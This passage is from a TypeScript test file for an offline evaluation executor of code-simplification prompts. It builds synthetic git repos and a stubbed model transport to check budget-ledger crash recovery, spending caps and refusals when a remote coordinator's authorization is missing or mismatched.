// Copyright (c) 2026 Garry Tan. MIT License.
// Strictly offline ($0 API spend, 0 Ubicloud VMs) end-to-end integration tests for
// src/scoring/simplify-eval/stage0-executor.ts and Step 11 pre-live hardenings.

import { afterAll, describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  ProgramBudgetLedger, ProgramBudgetRemoteClient, startProgramBudgetServer,
} from "../../../src/runner/budget/program-budget.ts";
import { priceRequest, reservationMicros } from "../../../src/runner/pricing/prices.ts";
import {
  FRONTIER_MODEL_ROUTES, SIMPLIFY_CONTRACT_SHA256, SIMPLIFY_MODEL_SLOTS, SIMPLIFY_SCHEMA_VERSION,
  computeCandidateRevisionSha256,
} from "../../../src/scoring/simplify-eval/index.ts";
import {
  DEFAULT_STRONGEST_GSTACK_PROMPT, STAGE0_WAVE_ID, isSafeArgPath, loadVerifiedControlPrompt, offlineVerifyStage0, readRegularFileFd, runStage0DriverCli, runStage0DriverCliAsync, verifySha256SumsFile,
} from "../../../src/scoring/simplify-eval/stage0-driver.ts";
import {
  GO_ISOLATION_ENV, STAGE0_MAX_CEILING_MICROS, auditTestWeakening, buildGoIsolationEnv, buildHiddenTestArgv, buildProviderRequest,
  computeStage0ScopeHash, createLiveModelTransport, extractJsonPayload, normalizePinnedProvider, parseSafeTestCommand, runStage0Executor, snapshotRepoFiles,
  type ModelCallRequest, type ModelCallResponse, type ModelTransport,
} from "../../../src/scoring/simplify-eval/stage0-executor.ts";

const tempDirs: string[] = [];
const makeTemp = (prefix: string): string => { const d = mkdtempSync(join(tmpdir(), prefix)); tempDirs.push(d); return d; };
const sha256Text = (s: string): string => createHash("sha256").update(s, "utf8").digest("hex");
const futureExpiry = (): string => new Date(Date.now() + 24 * 3600 * 1000).toISOString();
const SHARED_GOCACHE = makeTemp("simplify-s0-shared-gocache-");
const K_ANT = FRONTIER_MODEL_ROUTES["opus-5-5"].required_env_key;
const K_OR = FRONTIER_MODEL_ROUTES["neon-zdr"].required_env_key;
const K_GEM = FRONTIER_MODEL_ROUTES["opus-5-5"].forbid_env_keys[0];
const validEnv = (): Record<string, string> => ({ [K_ANT]: "present", [K_OR]: "present" });

afterAll(() => { while (tempDirs.length > 0) rmSync(tempDirs.pop()!, { recursive: true, force: true }); });

function initGitRepo(dir: string, files: Record<string, string>): string {
  mkdirSync(dir, { recursive: true });
  for (const [rel, content] of Object.entries(files)) {
    const full = join(dir, rel);
    mkdirSync(join(full, ".."), { recursive: true });
    writeFileSync(full, content, "utf8");
  }
  const gitHome = makeTemp("simplify-s0-init-home-");
  const run = (args: string[]) => {
    const r = spawnSync("git", args, {
      cwd: dir, encoding: "utf8",
      env: { PATH: process.env.PATH ?? "/usr/local/bin:/usr/bin:/bin", HOME: gitHome, GIT_AUTHOR_NAME: "Eval Test", GIT_AUTHOR_EMAIL: "eval@example.com", GIT_COMMITTER_NAME: "Eval Test", GIT_COMMITTER_EMAIL: "eval@example.com" },
    });
    if (r.status !== 0) throw new Error(`git ${args.join(" ")} failed: ${r.stderr}`);
    return r.stdout.trim();
  };
  run(["init", "-q"]);
  run(["add", "."]);
  run(["commit", "-q", "-m", "base"]);
  return run(["rev-parse", "HEAD"]);
}

function makeMiniStage0Suite(opts: { corpusMutate?: (c: Record<string, unknown>) => void } = {}) {
  const root = makeTemp("simplify-s0-suite-");
  const corpusDir = join(root, "corpus"), candDir = join(root, "candidate"), reposDir = join(root, "repos");
  mkdirSync(corpusDir, { recursive: true });
  mkdirSync(join(candDir, "prompts"), { recursive: true });

  // 1. TypeScript repo: genuine structural duplication + unseen follow-up
  const tsRepo = join(reposDir, "ts-real");
  const tsHead = initGitRepo(tsRepo, {
    "package.json": JSON.stringify({ name: "syn-ts-real", type: "module" }, null, 2) + "\n",
    "src/calc.ts": [
      "/** Computes positive integer totals cleanly. */",
      "export function sumPositiveA(nums: readonly number[]): number {",
      "  let acc = 0;",
      "  for (const n of nums) { if (n > 0) acc += n; }",
      "  return acc;",
      "}",
      "export function sumPositiveB(nums: readonly number[]): number {",
      "  let total = 0;",
      "  for (const x of nums) { if (x > 0) total += x; }",
      "  return total;",
      "}",
      "export function combinedTotal(a: readonly number[], b: readonly number[]): number {",
      "  return sumPositiveA(a) + sumPositiveB(b);",
      "}",
      "",
    ].join("\n"),
    "tests/calc.test.ts": [
      'import { expect, test } from "bun:test";',
      'import { combinedTotal } from "../src/calc.ts";',
      'test("combinedTotal sums positive numbers", () => { expect(combinedTotal([1, -2, 3], [4, -1])).toBe(8); });',
      "",
    ].join("\n"),
  });

  // 2. Go repo: tempting false duplicate with distinct error semantics + unseen follow-up
  const goRepo = join(reposDir, "go-fdup");
  const goHead = initGitRepo(goRepo, {
    "go.mod": "module example.com/fdup\n\ngo 1.20\n",
    "verify.go": [
      "package fdup",
      "",
      "// CheckUser validates user names (non-empty, max 32).",
      "func CheckUser(s string) bool { return len(s) > 0 && len(s) <= 32 }",
      "",
      "// CheckHost validates host labels (non-empty, max 63, no spaces).",
      "func CheckHost(s string) bool {",
      "\tif len(s) == 0 || len(s) > 63 { return false }",
      "\tfor i := 0; i < len(s); i++ { if s[i] == ' ' { return false } }",
      "\treturn true",
      "}",
      "",
    ].join("\n"),
    "verify_test.go": [
      "package fdup",
      'import "testing"',
      "func TestChecks(t *testing.T) {",
      '\tif !CheckUser("alice") || CheckUser("") { t.Fatal("user check failed") }',
      '\tif !CheckHost("api.example") || CheckHost("bad host") { t.Fatal("host check failed") }',
      "}",
      "",
    ].join("\n"),
  });

  // 3. Python repo: already lean no-edit-is-right + unseen follow-up
  const pyRepo = join(reposDir, "py-noedit");
  const pyHead = initGitRepo(pyRepo, {
    "parser.py": [
      '"""Minimal line tokenizer."""',
      "def split_nonempty(text: str) -> list[str]:",
      "    return [line.strip() for line in text.splitlines() if line.strip()]",
      "",
    ].join("\n"),
    "test_parser.py": [
      "import unittest",
      "from parser import split_nonempty",
      "class TestParser(unittest.TestCase):",
      "    def test_split(self):",
      '        self.assertEqual(split_nonempty("a\\n\\n b "), ["a", "b"])',
      "",
    ].join("\n"),
  });

  // Candidate prompt bundle + manifest + SHA256SUMS
  const prompts: Record<string, string> = {
    "simplify-single-pass": 'Single-pass candidate prompt. Reply ONLY with JSON {"action":"edit"|"no_edit","skill_activated":true,"edits":[...]}.',
    inventor: 'Read-only inventor prompt. Reply ONLY with JSON {"action":"no_edit","skill_activated":true,"edits":[]}.',
    minimalist: 'Read-only minimalist prompt. Reply ONLY with JSON {"action":"edit"|"no_edit","skill_activated":true,"edits":[...]}.',
    skeptic: 'Read-only skeptic prompt. Reply ONLY with JSON {"action":"approve"|"no_edit","skill_activated":true,"edits":[]}.',
  };
  const prompt_sha256s: Record<string, string> = {}, prompt_files: Record<string, string> = {}, candSums: string[] = [];
  for (const [k, text] of Object.entries(prompts)) {
    const rel = `prompts/${k}.txt`;
    writeFileSync(join(candDir, rel), text, "utf8");
    const h = sha256Text(text);
    prompt_sha256s[k] = h; prompt_files[k] = rel; candSums.push(`${h}  ${rel}`);
  }
  const roles = ["inventor", "minimalist", "skeptic"], supported_languages = ["typescript", "go", "python", "rust"], candidate_id = "syn-simplify-cand-v1";
  const revision_sha256 = computeCandidateRevisionSha256({ candidate_id, bound_contract_sha256: SIMPLIFY_CONTRACT_SHA256, prompt_sha256s, roles, supported_languages });
  const manifest = {
    schema_version: SIMPLIFY_SCHEMA_VERSION, candidate_id, revision_sha256, bound_contract_sha256: SIMPLIFY_CONTRACT_SHA256,
    prompt_sha256s, prompt_files,
    mode_safety_invariants: {
      default_readonly_three_role_views: true, disposable_isolated_worktree_proof_required: true,
      explicit_authorization_apply_required: true, unchanged_proven_revision_check_required: true,
      narrow_reviewable_apply_steps_required: true, zero_weakened_tests_allowed: true, zero_production_surface_edits: true,
    },
    roles, supported_languages, zero_production_surface_edits: true, budget_transfer_usd: 0,
  };
  const manifestText = JSON.stringify(manifest, null, 2) + "\n";
  writeFileSync(join(candDir, "candidate-manifest.json"), manifestText, "utf8");
  candSums.push(`${sha256Text(manifestText)}  candidate-manifest.json`);
  writeFileSync(join(candDir, "SHA256SUMS"), candSums.join("\n") + "\n", "utf8");

  const tsFuTest = [
    'import { expect, test } from "bun:test";',
    'import { formatTotal } from "../src/calc.ts";',
    'test("formatTotal formats positive sum", () => { expect(formatTotal([2, -1, 5])).toBe("total=7"); });',
    "",
  ].join("\n");
  const goFuTest = [
    "package fdup",
    'import "testing"',
    "func TestDeadlineFlag(t *testing.T) {",
    '\tif !CheckDeadlineMs(100) || CheckDeadlineMs(0) { t.Fatal("deadline check failed") }',
    "}",
    "",
  ].join("\n");
  const pyFuTest = [
    "import unittest",
    "from parser import count_nonempty",
    "class TestFollowup(unittest.TestCase):",
    "    def test_count(self):",
    '        self.assertEqual(count_nonempty("x\\n\\ny\\n"), 2)',
    "",
  ].join("\n");

  const corpus: Record<string, unknown> = {
    schema_version: SIMPLIFY_SCHEMA_VERSION, corpus_id: "syn-stage0-live-v1", wave_id: STAGE0_WAVE_ID,
    bound_contract_sha256: SIMPLIFY_CONTRACT_SHA256, frozen_before_candidate_inspection: true, cohort_sha256: "b".repeat(64),
    tasks: [
      {
        task_id: "syn-ts-real", repo_cluster_id: "cluster-ts", stratum: "real-simplification-with-followup", language: "typescript",
        contemporaneous_cutoff_ok: true, repo_path: tsRepo, base_commit_sha: tsHead,
        followup_prompt_text: "Export formatTotal(nums) returning total=<positive sum> and keep all tests passing.",
        workspace_handoff_notes: "Workspace checked out at pinned base commit.",
        toolchain: { existing_test_cmd: "bun test", hidden_followup_test_cmd: "bun test", tripwire_runner: "bun" },
        hidden_followup_test: { rel_path: "tests/followup.test.ts", content: tsFuTest, sha256: sha256Text(tsFuTest) },
      },
      {
        task_id: "syn-go-false-dup", repo_cluster_id: "cluster-go", stratum: "tempting-false-duplicate", language: "go",
        contemporaneous_cutoff_ok: true, repo_path: goRepo, base_commit_sha: goHead,
        followup_prompt_text: "Add CheckDeadlineMs(ms int) bool returning ms > 0 and keep all tests passing.",
        workspace_handoff_notes: "Workspace checked out at pinned base commit.",
        toolchain: { existing_test_cmd: "go test -count=1 ./...", hidden_followup_test_cmd: "go test -count=1 ./...", tripwire_runner: "go" },
        hidden_followup_test: { rel_path: "followup_test.go", content: goFuTest, sha256: sha256Text(goFuTest) },
      },
      {
        task_id: "syn-py-noedit", repo_cluster_id: "cluster-py", stratum: "no-edit-is-right", language: "python",
        contemporaneous_cutoff_ok: true, repo_path: pyRepo, base_commit_sha: pyHead,
        followup_prompt_text: "Add count_nonempty(text) returning the number of non-empty lines.",
        workspace_handoff_notes: "Workspace checked out at pinned base commit.",
        toolchain: { existing_test_cmd: "python3 -m unittest", hidden_followup_test_cmd: "python3 -m unittest", tripwire_runner: "unittest" },
        hidden_followup_test: { rel_path: "test_followup.py", content: pyFuTest, sha256: sha256Text(pyFuTest) },
      },
    ],
  };
  opts.corpusMutate?.(corpus);
  const corpusText = JSON.stringify(corpus, null, 2) + "\n";
  const corpusPath = join(corpusDir, "stage0-corpus.json");
  const corpusSha = sha256Text(corpusText);
  writeFileSync(corpusPath, corpusText, "utf8");
  writeFileSync(join(corpusDir, "STAGE0_SHA256SUMS"), `${corpusSha}  stage0-corpus.json\n`, "utf8");

  return { root, corpusDir, corpusPath, corpusSha, cohortSha: "b".repeat(64), candDir, revision_sha256, tsRepo, goRepo, pyRepo };
}

function makeUsage(req: ModelCallRequest, mult = 1): Record<string, unknown> {
  if (req.provider === "anthropic") return { input_tokens: 400 * mult, output_tokens: 120 * mult };
  return { prompt_tokens: 400 * mult, completion_tokens: 120 * mult };
}

function makeStubTransport(opts: {
  crashOnCallIndex?: number;
  overrunOnCallIndex?: number;
  onRequest?: (req: ModelCallRequest, callIndex: number) => void;
} = {}): { transport: ModelTransport; calls: ModelCallRequest[] } {
  const calls: ModelCallRequest[] = [];
  const simplifiedTs = [
    "/** Computes positive integer totals cleanly. */",
    "const sumPos = (nums: readonly number[]): number => nums.reduce((s, n) => (n > 0 ? s + n : s), 0);",
    "export const combinedTotal = (a: readonly number[], b: readonly number[]): number => sumPos(a) + sumPos(b);",
    "",
  ].join("\n");
  const followupTs = (simplified: boolean) => (simplified ? simplifiedTs : [
    "/** Computes positive integer totals cleanly. */",
    "export function sumPositiveA(nums: readonly number[]): number { let acc = 0; for (const n of nums) if (n > 0) acc += n; return acc; }",
    "export function sumPositiveB(nums: readonly number[]): number { let total = 0; for (const x of nums) if (x > 0) total += x; return total; }",
    "export function combinedTotal(a: readonly number[], b: readonly number[]): number { return sumPositiveA(a) + sumPositiveB(b); }",
    "",
  ].join("\n")) + 'export const formatTotal = (nums: readonly number[]): string => "total=" + nums.reduce((s, n) => (n > 0 ? s + n : s), 0);\n';
  const followupGoGood = [
    "package fdup",
    "func CheckUser(s string) bool { return len(s) > 0 && len(s) <= 32 }",
    "func CheckHost(s string) bool { if len(s) == 0 || len(s) > 63 { return false }; for i := 0; i < len(s); i++ { if s[i] == ' ' { return false } }; return true }",
    "func CheckDeadlineMs(ms int) bool { return ms > 0 }",
    "",
  ].join("\n");
  const followupGoWrong = followupGoGood.replace("ms > 0", "ms > 9999");
  const followupPy = [
    '"""Minimal line tokenizer."""',
    "def split_nonempty(text: str) -> list[str]:",
    "    return [line.strip() for line in text.splitlines() if line.strip()]",
    "def count_nonempty(text: str) -> int:",
    "    return len(split_nonempty(text))",
    "",
  ].join("\n");

  const transport: ModelTransport = {
    async send(req: ModelCallRequest): Promise<ModelCallResponse> {
      const idx = calls.length;
      calls.push(req);
      opts.onRequest?.(req, idx);
      if (opts.crashOnCallIndex !== undefined && idx === opts.crashOnCallIndex) {
        throw new Error("SIMULATED_MID_CALL_CRASH");
      }
      const routed = req.slot === "neon-zdr" ? "Google Vertex" : req.slot === "particle-1" ? "Particle AI" : undefined;
      const usage = opts.overrunOnCallIndex !== undefined && idx === opts.overrunOnCallIndex
        ? (req.provider === "anthropic" ? { input_tokens: 200_000, output_tokens: 100_000 } : { prompt_tokens: 200_000, completion_tokens: 100_000, cost: 2.5 })
        : makeUsage(req);
      if (req.phase === "preflight") return { text: "OK", usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `pf-${idx}` };
      if (req.phase === "upfront") {
        // Deliberately emit skill_activated:true even on direct-prompt to verify executor enforces false
        if (req.taskId === "syn-ts-real") {
          if (req.role === "inventor") return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `up-${idx}` };
          if (req.role === "skeptic") return { text: JSON.stringify({ action: "approve", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `up-${idx}` };
          return { text: JSON.stringify({ action: "edit", skill_activated: true, edits: [{ path: "src/calc.ts", content: simplifiedTs }] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `up-${idx}` };
        }
        return { text: JSON.stringify({ action: "no_edit", skill_activated: true, edits: [] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `up-${idx}` };
      }
      // Follow-up phase: untouched-original passes 2/3 tasks (66.7% < 75% ceiling), simplified arms pass 3/3
      if (req.taskId === "syn-ts-real") {
        const simplified = req.conditionId !== "untouched-original";
        return { text: JSON.stringify({ action: "edit", edits: [{ path: "src/calc.ts", content: followupTs(simplified) }] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `fu-${idx}` };
      }
      if (req.taskId === "syn-go-false-dup") {
        const code = req.conditionId === "untouched-original" ? followupGoWrong : followupGoGood;
        return { text: JSON.stringify({ action: "edit", edits: [{ path: "verify.go", content: code }] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `fu-${idx}` };
      }
      return { text: JSON.stringify({ action: "edit", edits: [{ path: "parser.py", content: followupPy }] }), usage, ...(routed ? { routed_provider: routed } : {}), receipt_ref: `fu-${idx}` };
    },
  };
  return { transport, calls };
}

describe("Stage-0 live executor offline budget enforcement ($0 API, 0 VMs)", () => {
  test("Test A: real crash + interrupt + resume preserves all 3 cost buckets (preflights + settled + unknown) and bounds Lease 2 strictly", async () => {
    const fx = makeMiniStage0Suite();
    const dbPath = join(fx.root, "program-budget.sqlite");
    const outDir = join(fx.root, "out");
    const programId = "simplify-stage0-test-a";

    // Run 1: completes all 3 preflights (calls 0..2), completes 4 cells (calls 3..13), crashes mid-call on cell 5 (call 14)
    const stub1 = makeStubTransport({ crashOnCallIndex: 14 });
    const run1 = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: SHARED_GOCACHE,
      leaseId: "lease-run-1", env: validEnv(), transport: stub1.transport,
    });
    expect(run1.ok).toBe(false);
    expect(run1.status).toBe("crashed");
    expect(run1.preflights_completed).toEqual([...SIMPLIFY_MODEL_SLOTS]);
    expect(run1.cells_completed).toBeGreaterThanOrEqual(4);
    expect(run1.cells_completed).toBeLessThan(45);

    // Inspect real SQLite ledger directly after crash: ALL THREE buckets must be > 0
    const inspectDb = ProgramBudgetLedger.open(dbPath);
    const afterCrash = inspectDb.getProgramBudgetStatus(programId);
    inspectDb.close();
    expect(afterCrash.ceiling_micros).toBe(STAGE0_MAX_CEILING_MICROS);
    expect(afterCrash.preflight_micros).toBeGreaterThan(0);
    expect(afterCrash.settled_micros).toBeGreaterThan(0);
    expect(afterCrash.unknown_micros).toBeGreaterThan(0);
    expect(afterCrash.active_reserved_micros).toBe(0);
    const expectedRemaining = afterCrash.ceiling_micros - afterCrash.preflight_micros - afterCrash.settled_micros - afterCrash.unknown_micros;
    expect(afterCrash.remaining_micros).toBe(expectedRemaining);

    // Prove Lease 2 CANNOT exceed ceiling - preflights - settled - unknown
    const overStub = makeStubTransport();
    const overAttempt = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: SHARED_GOCACHE,
      resume: true, leaseId: "lease-over-attempt", requestedLeaseMicros: expectedRemaining + 1,
      env: validEnv(), transport: overStub.transport,
    });
    expect(overAttempt.ok).toBe(false);
    expect(overAttempt.status).toBe("cap_stop");
    expect(overAttempt.stop_code).toBe("CAP_STOP");
    expect(overAttempt.lease_id).toBeNull();
    expect(overStub.calls.length).toBe(0);

    // Run 2 (--resume): Lease 2 inherits exact remaining, skips completed preflights and cells idempotently, completes cleanly
    const stub2 = makeStubTransport();
    const run2 = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId, budgetDbPath: dbPath, outputDir: outDir, goCacheDir: SHARED_GOCACHE,
      resume: true, leaseId: "lease-run-2", env: validEnv(), transport: stub2.transport,
    });
    expect(run2.ok).toBe(true);
    expect(run2.status).toBe("completed");
    expect(run2.cells_completed).toBe(45);
    expect(run2.evaluation?.verdict).toBe("PROCEED_TO_CALIBRATION");
    // Zero duplicate preflight calls on resume!
    expect(stub2.calls.filter((c) => c.phase === "preflight").length).toBe(0);
    // Completed cells from Run 1 were skipped idempotently
    const completedCellKeysRun1 = new Set(run1.trials.map((t) => `${t.model_slot}::${t.task_id}::${t.condition_id}`));
    for (const c of stub2.calls) {
      if (c.taskId && c.conditionId) expect(completedCellKeysRun1.has(`${c.slot}::${c.taskId}::${c.conditionId}`)).toBe(false);
    }
    // All 3 buckets preserved cumulatively and total exposure strictly <= $20.91
    const finalSt = run2.budget_status!;
    expect(finalSt.preflight_micros).toBe(afterCrash.preflight_micros);
    expect(finalSt.unknown_micros).toBe(afterCrash.unknown_micros);
    expect(finalSt.settled_micros).toBeGreaterThan(afterCrash.settled_micros);
    const totalExposure = finalSt.preflight_micros + finalSt.settled_micros + finalSt.unknown_micros + finalSt.active_reserved_micros;
    expect(totalExposure).toBeLessThanOrEqual(STAGE0_MAX_CEILING_MICROS);
    expect(run2.api_spend_usd).toBeLessThanOrEqual(20.91);

    // Also prove hard-kill recovery (SIGKILL leaving an open lease with an active 'reserved' call) transitions it to 'unknown' on resume
    const dbHard = join(fx.root, "hard-kill.sqlite"), outHard = join(fx.root, "out-hard");
    const hardScope = computeStage0ScopeHash({ contract_sha256: SIMPLIFY_CONTRACT_SHA256, corpus_sha256: fx.corpusSha, cohort_sha256: fx.cohortSha, candidate_revision_sha256: fx.revision_sha256, wave_id: STAGE0_WAVE_ID });
    const hLedger = ProgramBudgetLedger.open(dbHard);
    hLedger.bindProgramBudget({ program_id: "hard-kill-prog", approved_scope_hash: hardScope, ceiling_micros: STAGE0_MAX_CEILING_MICROS, expires_at_utc: futureExpiry(), stop_conditions: ["ceiling_exhausted"], owner_approval_ref: "ref-hard", auth_version: 1 });
    hLedger.recordPreflight("hard-kill-prog", "hard-kill-prog:pf:opus-5-5", 2000, "pf");
    hLedger.openLease({ program_id: "hard-kill-prog", lease_id: "orphan-l1", worker_id: "w1", approved_scope_hash: hardScope, requested_micros: 15_000_000 });
    hLedger.reserveCall({ program_id: "hard-kill-prog", lease_id: "orphan-l1", idempotency_key: "orphan-k1", call_ref: "orphan-call", max_micros: 500_000, approved_scope_hash: hardScope });
    const hardAuthId = hLedger.authority_id;
    hLedger.close();
    mkdirSync(outHard, { recursive: true });
    writeFileSync(join(outHard, "stage0-checkpoint.json"), JSON.stringify({
      schema_version: SIMPLIFY_SCHEMA_VERSION, authority_id: hardAuthId, program_id: "hard-kill-prog", approved_scope_hash: hardScope,
      contract_sha256: SIMPLIFY_CONTRACT_SHA256, corpus_sha256: fx.corpusSha, cohort_sha256: fx.cohortSha,
      candidate_revision_sha256: fx.revision_sha256, control_prompt_sha256: sha256Text(DEFAULT_STRONGEST_GSTACK_PROMPT), active_lease_id: "orphan-l1",
      preflight_probes_usd: 0.002, preflights_completed: ["opus-5-5"], trials_by_key: {},
    }), "utf8");
    const hStub = makeStubTransport({ crashOnCallIndex: 0 });
    await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 20.91, programId: "hard-kill-prog", budgetDbPath: dbHard, outputDir: outHard, goCacheDir: SHARED_GOCACHE,
      resume: true, env: validEnv(), transport: hStub.transport,
    });
    const hAfter = ProgramBudgetLedger.open(dbHard);
    const hSt = hAfter.getProgramBudgetStatus("hard-kill-prog");
    hAfter.close();
    expect(hSt.unknown_micros).toBe(500_000);
    expect(hSt.active_reserved_micros).toBe(0);
    expect(hSt.open_leases.length).toBe(0);
  }, 60_000);

  test("Test B: CAP_STOP hard pre-dispatch stop and late-overrun halt fire zero extra transport calls", async () => {
    const fx = makeMiniStage0Suite();

    // B1: Pre-dispatch CAP_STOP on preflight when ceiling is smaller than conservative probe reservation
    const stubPf = makeStubTransport();
    const resPf = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 0.0001, programId: "cap-stop-pf", budgetDbPath: join(fx.root, "b1.sqlite"), goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: stubPf.transport,
    });
    expect(resPf.ok).toBe(false);
    expect(resPf.status).toBe("cap_stop");
    expect(resPf.stop_code).toBe("CAP_STOP");
    expect(stubPf.calls.length).toBe(0);

    // B2: Pre-dispatch CAP_STOP on first cell call whose conservative max_micros breaches remaining ceiling
    const builtOpus = buildProviderRequest("opus-5-5", "s", "p", 8192, false);
    const cellWorstMicros = reservationMicros(priceRequest("anthropic", builtOpus.body, builtOpus.cap, "/v1/messages"));
    const tightUsd = Math.max(0.05, Math.floor((cellWorstMicros * 0.5) / 1000) / 1000);
    const stubPre = makeStubTransport();
    const resPre = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: tightUsd, programId: "cap-stop-cell", budgetDbPath: join(fx.root, "b2.sqlite"), goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: stubPre.transport,
    });
    expect(resPre.ok).toBe(false);
    expect(resPre.status).toBe("cap_stop");
    expect(resPre.stop_code).toBe("CAP_STOP");
    // Only the 3 preflights ran; ZERO cell calls dispatched after pre-dispatch CAP_STOP!
    expect(stubPre.calls.length).toBe(3);
    expect(stubPre.calls.every((c) => c.phase === "preflight")).toBe(true);

    // B3: Late-overrun settlement halt: call #3 (first cell call after 3 preflights) settles above ceiling -> immediate CAP_STOP, zero extra calls
    const stubOver = makeStubTransport({ overrunOnCallIndex: 3 });
    const resOver = await runStage0Executor({
      corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
      maxUsd: 1.0, programId: "cap-stop-overrun", budgetDbPath: join(fx.root, "b3.sqlite"), goCacheDir: SHARED_GOCACHE,
      env: validEnv(), transport: stubOver.transport,
    });
    expect(resOver.ok).toBe(false);
    expect(resOver.status).toBe("cap_stop");
    expect(resOver.stop_code).toBe("CAP_STOP");
    expect(stubOver.calls.length).toBe(4);
    expect(resOver.budget_status?.stopped_reasons).toContain("overrun_ceiling_exhausted");
  }, 60_000);

  test("Test C: remote ProgramBudgetCoordinator mode succeeds with worker token + authority_id and refuses split-brain/missing auth with 0 calls", async () => {
    const fx = makeMiniStage0Suite();
    const coordDb = join(fx.root, "coord.sqlite");
    const ledger = ProgramBudgetLedger.open(coordDb);
    const workerToken = "worker-stage0-token-local", adminToken = "admin-stage0-token-local";
    const server = startProgramBudgetServer({ ledger, authToken: workerToken, adminToken });
    const programId = "simplify-stage0-remote";
    const scopeHash = computeStage0ScopeHash({
      contract_sha256: SIMPLIFY_CONTRACT_SHA256, corpus_sha256: fx.corpusSha,
      cohort_sha256: fx.cohortSha, candidate_revision_sha256: fx.revision_sha256, wave_id: STAGE0_WAVE_ID,
    });
    try {
      const boot = await ProgramBudgetRemoteClient.bootstrap({
        baseUrl: server.url, adminToken,
        auth: {
          program_id: programId, approved_scope_hash: scopeHash, ceiling_micros: STAGE0_MAX_CEILING_MICROS,
          expires_at_utc: futureExpiry(), stop_conditions: ["ceiling_exhausted", "scope_drift", "stage0_hold"],
          owner_approval_ref: "stage0-remote-ref-1", auth_version: 1,
        },
      });
      expect(boot.authority_id).toBe(server.authority_id);

      // Coordinator without durable checkpoint outputDir -> 0 transport calls
      const noOutStub = makeStubTransport();
      const noOut = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId, budgetCoordinatorUrl: server.url, budgetWorkerToken: workerToken,
        expectedAuthorityId: server.authority_id, goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: noOutStub.transport,
      });
      expect(noOut.ok).toBe(false);
      expect(noOut.issues).toContain("COORDINATOR_CHECKPOINT_DIR_REQUIRED");
      expect(noOutStub.calls.length).toBe(0);

      // Split-brain refusal: wrong expectedAuthorityId -> 0 transport calls
      const badAuthStub = makeStubTransport();
      const badAuth = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId, budgetCoordinatorUrl: server.url, budgetWorkerToken: workerToken,
        expectedAuthorityId: "pba_mismatched_authority", outputDir: join(fx.root, "bad-auth-out"), goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: badAuthStub.transport,
      });
      expect(badAuth.ok).toBe(false);
      expect(badAuth.issues.some((e) => e.includes("AUTHORITY_MISMATCH"))).toBe(true);
      expect(badAuthStub.calls.length).toBe(0);

      // Missing worker token -> 0 transport calls
      const noTokStub = makeStubTransport();
      const noTok = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId, budgetCoordinatorUrl: server.url, expectedAuthorityId: server.authority_id,
        outputDir: join(fx.root, "no-tok-out"), goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: noTokStub.transport,
      });
      expect(noTok.ok).toBe(false);
      expect(noTok.issues).toContain("BUDGET_WORKER_TOKEN_REQUIRED");
      expect(noTokStub.calls.length).toBe(0);

      // Ephemeral / missing DB path -> 0 transport calls
      const ephStub = makeStubTransport();
      const eph = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId, budgetDbPath: ":memory:", goCacheDir: SHARED_GOCACHE, env: validEnv(), transport: ephStub.transport,
      });
      expect(eph.ok).toBe(false);
      expect(eph.issues.some((e) => e.includes("EPHEMERAL_LEDGER_FORBIDDEN"))).toBe(true);
      expect(ephStub.calls.length).toBe(0);

      // Valid remote coordinator run succeeds end-to-end
      const okStub = makeStubTransport();
      const okRes = await runStage0Executor({
        corpusPath: fx.corpusPath, candidateDir: fx.candDir, expectedRevisionSha256: fx.revision_sha256,
        maxUsd: 20.91, programId, budgetCoordinatorUrl: server.url, budgetWorkerToken: workerToken,
        expectedAuthorityId: server.authority_id, outputDir: join(fx.root, "remote-out"), goCacheDir: SHARED_GOCACHE,
        env: validEnv(), transport: okStub.transport,
      });
      expect(okRes.ok).toBe(true);
      expect(okRes.authority_id).toBe(server.authority_id);
      expect(okRes.cells_completed).toBe(45);
      expect(okRes.evaluation?.verdict).toBe("PROCEED_TO_CALIBRATION");
      expect(okRes.budget_status?.preflight_micros).toBeGreaterThan(0);
      expect(okRes.budget_status?.settled_micros).toBeGreaterThan(0);
